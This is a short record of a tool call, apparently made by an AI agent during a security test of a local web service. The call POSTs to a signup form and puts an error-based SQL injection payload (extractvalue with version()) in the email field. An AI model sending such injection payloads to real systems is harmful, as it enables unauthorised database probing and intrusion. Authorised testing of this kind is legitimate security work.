# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 超时10s","directly_call_identifier":"signup_email_error","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"fullname=test\u0026email=' AND extractvalue(1,concat(0x7e,version()))--\u0026password=pass","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32859/send.php"},"identifier":"signup_email_error","next_movements":[{"id":"signup_test_payloads","op":"doing"}]}
```

